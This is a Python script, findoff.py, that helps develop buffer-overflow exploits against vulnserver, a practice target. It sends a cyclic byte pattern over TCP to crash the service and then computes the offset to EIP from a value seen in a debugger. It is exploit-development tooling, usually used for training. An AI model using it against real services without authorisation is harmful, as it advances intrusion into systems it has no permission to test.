import socket
import argparse
import sys


def print_help():
    print("""
Offset Finder for Buffer Overflow Vulnerability Detection
---------------------------------------------------------------------

SYNOPSIS
    python3 findoff.py [-i IP] [-p PORT] [-cl CRASH_LEN]
    python3 findoff.py [--ip IP] [--port PORT] [--crash-len CRASH_LEN] [-h] [--help]

DESCRIPTION
    Designed to identify Offset to EIP in buffer overflow vulnerabilities by sending a cyclic pattern and analyzing the crash.
    Use after identifying approximate crash length with fuzz.py to find exact EIP offset for exploit development - Ideal for testing vulnserver by Sorathiya Viral.    
    
    Tested with vulnserver only, but can be adapted for other TCP services by modifying the payload and response handling logic.

OPTIONS
    -i IP       --ip IP             Target IP address (REQUIRED)
    -p PORT     --port PORT         Target TCP port (REQUIRED) [1-65535]
    -cl N       --crash-len N       Approx crash length identified from fuzz.py (REQUIRED)
    -eip VAL    --eip-value VAL     EIP value observed in debugger (8 hex chars, e.g., 41343341) for offset analysis (optional)

    -h          --help              Show this help message and exit

VALID ARGUMENTS
    IP          : valid IPv4 format (xxx.xxx.xxx.xxx)
    PORT        : 1-65535
    CRASH_LEN   : 16-10000 (approx length where crash occurs from fuzz.py)
    EIP_VALUE   : 8-character hex value (e.g., 41343341)
          
AUTHOR
    Sorathiya Viral - https://github.com/Sorathiya-Viral

VERSION
    2.0 (2026-02-07) - EIP offset Analyzer added to original script
    """)
    sys.exit(0)


def validate_args(ip, port, crash_len, eip_value):
    """
    Standalone argument validator - returns True/False only.
    Note: This is a basic validation and can be enhanced with more robust checks
    """
    # IP validation (basic IPv4 format check)
    ip_parts = ip.strip().split('.')
    if len(ip_parts) != 4:
        return False
    for part in ip_parts:
        if not part.isdigit():
            return False
        num = int(part)
        if num < 0 or num > 255:
            return False
    
    # Port validation
    if not isinstance(port, int) or not (1 <= port <= 65535):
        return False
    
    # Length validations
    if not isinstance(crash_len, int) or crash_len < 16 or crash_len > 10000:
        return False
    
    # EIP value validation (if provided)
    if eip_value is not None:
        if not isinstance(eip_value, str) or len(eip_value) != 8:
            return False
        try:
            int(eip_value, 16)  # Check if it's a valid hex string
        except ValueError:
            return False
    
    return True


def create_cyclic_pattern(length):
    # Classic 3-byte cyclic pattern: AAAA, AAAB, ...
    charset1 = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    charset2 = b"abcdefghijklmnopqrstuvwxyz"
    charset3 = b"0123456789"
    pattern = b""
    for a in charset1:
        for b in charset2:
            for c in charset3:
                if len(pattern) >= length:
                    return pattern[:length]
                pattern += bytes([a, b, c])
    return pattern[:length]


def analyze_eip_offset(eip_value_hex, pattern):
    if len(eip_value_hex) != 8:
        print("\n[!] EIP must be exactly 8 hex characters (e.g., 41343341)")
        return None
    
    try:
        eip_bytes = bytes.fromhex(eip_value_hex)
        offset = pattern.index(eip_bytes)
        return offset
    except ValueError:
        print(f"\n[!] EIP value '{eip_value_hex}' not found in pattern!")
        print("   [!] Verify EIP value from debugger")
        print("   [!] Check for bad characters filtering")
        return None
    except Exception as e:
        print(f"\n[!] Analysis error: {e}")
        return None



def main(TARGET_IP, TARGET_PORT, PATTERN_LENGTH, EIP_VALUE=None):

    if not validate_args(TARGET_IP, TARGET_PORT, PATTERN_LENGTH, EIP_VALUE):
        print("\n[!] Invalid arguments provided. Please check the help manual for correct usage.\n")
        sys.exit(1)

    pattern = create_cyclic_pattern(PATTERN_LENGTH)
    print(f"[*] Generating cyclic pattern of length {PATTERN_LENGTH}...")
    
    if EIP_VALUE is not None:
        EIP_VALUE = ''.join(reversed([EIP_VALUE[i:i+2] for i in range(0, len(EIP_VALUE), 2)]))  # Reverse for little-endian representation
        print(f"[*] Analyzing EIP offset for value : {EIP_VALUE} (little-endian)")
        offset = analyze_eip_offset(EIP_VALUE, pattern)
        if offset is not None:
            print(f"\n[+] EIP Offset found at byte position : {offset}")
            print(f"[+] Offset to EIP : {offset} bytes")
        return
    else:
        s = None
        try:
            print(f"[*] Sending cyclic pattern of length {PATTERN_LENGTH}...")
            s = socket.socket()
            s.settimeout(0.5)
            s.connect((TARGET_IP, TARGET_PORT))
            s.sendall(pattern)
            s.close()
            print("\n[+] Pattern sent successfully. Check for crash and EIP value in debugger.")
        except Exception as e:
            print(f"\n[!] Connection error : {e}")
            return False
        finally:
            if s:
                try:
                    s.close()
                except:
                    pass


if __name__ == "__main__":

    for arg in sys.argv[1:]:
        if arg in ['-h', '--help']:
            print_help()

    # Check for no args or help flag first
    if len(sys.argv) == 1:
        print("\n[!] No arguments provided. Use -h or --help for usage information.\n")

    parser = argparse.ArgumentParser(
        add_help=False,
        description='Offset finder for vulnserver to identify exact EIP offset in buffer overflow vulnerabilities by sending a cyclic pattern and analyzing crash.'
    )

    parser.add_argument('-i', '--ip', type=str, required=True, help='Target IP')
    parser.add_argument('-p', '--port', type=int, required=True, help='Target Port')
    parser.add_argument('-cl', '--crash-len', type=int, required=True, help='Approx payload length where crash occurs (from fuzz.py)')
    parser.add_argument('-eip', '--eip-value', type=str, help='EIP value observed in debugger (8 hex chars, e.g., 41343341) for offset analysis')

    try:
        args = parser.parse_args()
        main(args.ip, args.port, args.crash_len, args.eip_value)
    except SystemExit:
        print("\n[!] Something is wrong with the arguments provided .... Use following Help Manual for correct usage.\n")
        print_help()
